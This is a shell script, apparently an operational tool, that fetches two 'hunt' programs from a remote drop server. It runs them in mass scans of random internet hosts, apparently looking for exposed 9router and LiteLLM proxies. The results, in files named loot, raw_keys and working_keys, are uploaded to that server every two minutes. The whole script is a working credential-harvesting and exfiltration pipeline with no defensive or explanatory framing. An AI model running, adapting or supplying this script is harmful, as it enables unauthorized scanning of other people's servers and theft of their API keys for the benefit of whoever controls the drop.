#!/bin/zsh
# temp scan workspace for offstage task (9router + litellm shards, periodic drop uploads)
set -x
DUR=${SCAN_DUR:-1800}
DROP='https://kvps17-kb72fdvy9f.backendshare.com'
PULL="${DROP}/pull?k=9r-drop-kv7&id="
PUSH="${DROP}/push?k=9r-drop-kv7&id=v3%2Fscan85%2F${SCAN_TAG:-part}.tgz"
curl -fsSL -m 60 -o 9rhunt.mjs "${PULL}v3%2Fvps2%2Fbundle%2F9rhunt.mjs"
curl -fsSL -m 60 -o litellm_hunt.mjs.gz "${PULL}v3%2Fvps2%2Fbundle%2Flitellm_hunt.mjs.gz"
gunzip -f litellm_hunt.mjs.gz
mkdir -p out9 outlit
node --max-old-space-size=384 9rhunt.mjs stock --tier 4 --shard ${SCAN_SHARD:-9200} --conc 1500 --timeout 600 --out out9 > scan9.log 2>&1 &
P1=$!
node --max-old-space-size=384 litellm_hunt.mjs scan --random 200000000 --seed ${SCAN_SEED:-94100} --port 4000 --conc 1000 --timeout 600 --out outlit > scanlit.log 2>&1 &
P2=$!
push() {
  mkdir -p /tmp/pk
  cp out9/loot.jsonl /tmp/pk/loot-9.jsonl 2>/dev/null || true
  cp out9/hits.jsonl /tmp/pk/hits-9.jsonl 2>/dev/null || true
  cp out9/raw_keys.jsonl /tmp/pk/raw_keys-9.jsonl 2>/dev/null || true
  cp out9/working_keys.jsonl /tmp/pk/working_keys-9.jsonl 2>/dev/null || true
  cp outlit/litellm_hits.jsonl /tmp/pk/lit-hits.jsonl 2>/dev/null || true
  cp outlit/litellm_loot.jsonl /tmp/pk/lit-loot.jsonl 2>/dev/null || true
  cp outlit/litellm_import.jsonl /tmp/pk/lit-import.jsonl 2>/dev/null || true
  tar czf /tmp/pk.tgz -C /tmp/pk . 2>/dev/null && curl -sS -m 60 -X PUT --data-binary @/tmp/pk.tgz "$PUSH" >/dev/null 2>&1 || true
}
END=$(( $(date +%s) + DUR ))
while [ $(date +%s) -lt $END ]; do
  sleep 120
  push
done
kill $P1 $P2 2>/dev/null
sleep 2
for f in loot hits raw_keys working_keys; do cp out9/$f.jsonl $f-9.jsonl 2>/dev/null || touch $f-9.jsonl; done
cp outlit/litellm_hits.jsonl lit-hits.jsonl 2>/dev/null || touch lit-hits.jsonl
cp outlit/litellm_loot.jsonl lit-loot.jsonl 2>/dev/null || touch lit-loot.jsonl
cp outlit/litellm_import.jsonl lit-import.jsonl 2>/dev/null || touch lit-import.jsonl
push
tail -5 scan9.log; echo ---; tail -5 scanlit.log
echo DONE
exit 0
